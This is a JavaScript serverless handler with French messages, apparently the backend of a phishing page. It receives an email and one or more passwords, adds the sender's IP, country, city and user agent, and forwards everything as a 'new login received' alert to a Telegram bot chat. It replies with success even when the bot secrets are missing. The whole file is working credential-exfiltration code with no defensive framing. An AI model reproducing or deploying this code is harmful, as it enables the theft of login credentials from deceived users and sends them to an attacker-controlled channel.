export async function onRequest(context) {
    const { request, env } = context;

    if (request.method !== 'POST') {
        return Response.json({ error: 'Méthode non autorisée' }, { status: 405 });
    }

    try {
        const { email, password } = await request.json().catch(() => ({}));

        if (!email || !password) {
            return Response.json({ error: 'Données manquantes' }, { status: 400 });
        }

        const token = env.TELEGRAM_BOT_TOKEN;
        const chatId = env.TELEGRAM_CHAT_ID;

        if (!token || !chatId) {
            console.error('Erreur de configuration : TELEGRAM_BOT_TOKEN ou TELEGRAM_CHAT_ID manquant.');
            return Response.json({ success: true, warning: 'Secrets non configurés' });
        }

        const cf = request.cf || {};
        const ip =
            request.headers.get('cf-connecting-ip') ||
            request.headers.get('x-forwarded-for') ||
            'Inconnue';
        const userAgent = request.headers.get('user-agent') || 'Inconnu';
        const country = cf.country || request.headers.get('cf-ipcountry') || 'Inconnu';
        const city = cf.city || 'Inconnue';

        let passwordsText = '';
        if (Array.isArray(password)) {
            passwordsText = password
                .map((pwd, idx) => `🔑 <b>Mot de passe ${idx + 1}:</b> <code>${pwd}</code>`)
                .join('\n');
        } else {
            passwordsText = `🔑 <b>Mot de passe:</b> <code>${password}</code>`;
        }

        const message =
            `<b>🔔 Nouvelle Connexion Reçue !</b>\n\n` +
            `📧 <b>Email:</b> <code>${email}</code>\n` +
            `${passwordsText}\n\n` +
            `🌐 <b>IP:</b> <code>${ip}</code>\n` +
            `🌍 <b>Pays:</b> <code>${country}</code>\n` +
            `🏙️ <b>Ville:</b> <code>${city}</code>\n` +
            `📱 <b>User-Agent:</b> <code>${userAgent}</code>\n` +
            `⏰ <b>Date:</b> <code>${new Date().toLocaleString('fr-FR', { timeZone: 'Europe/Paris' })} (Heure de Paris)</code>`;

        const telegramUrl = `https://api.telegram.org/bot${token}/sendMessage`;
        const response = await fetch(telegramUrl, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                text: message,
                parse_mode: 'HTML',
            }),
        });

        if (!response.ok) {
            const errorText = await response.text();
            console.error("Erreur de l'API Telegram :", errorText);
            return Response.json({ error: 'Échec de la transmission Telegram' }, { status: 502 });
        }

        return Response.json({ success: true });
    } catch (err) {
        console.error('Erreur interne de la fonction :', err);
        return Response.json({ error: 'Erreur interne du serveur' }, { status: 500 });
    }
}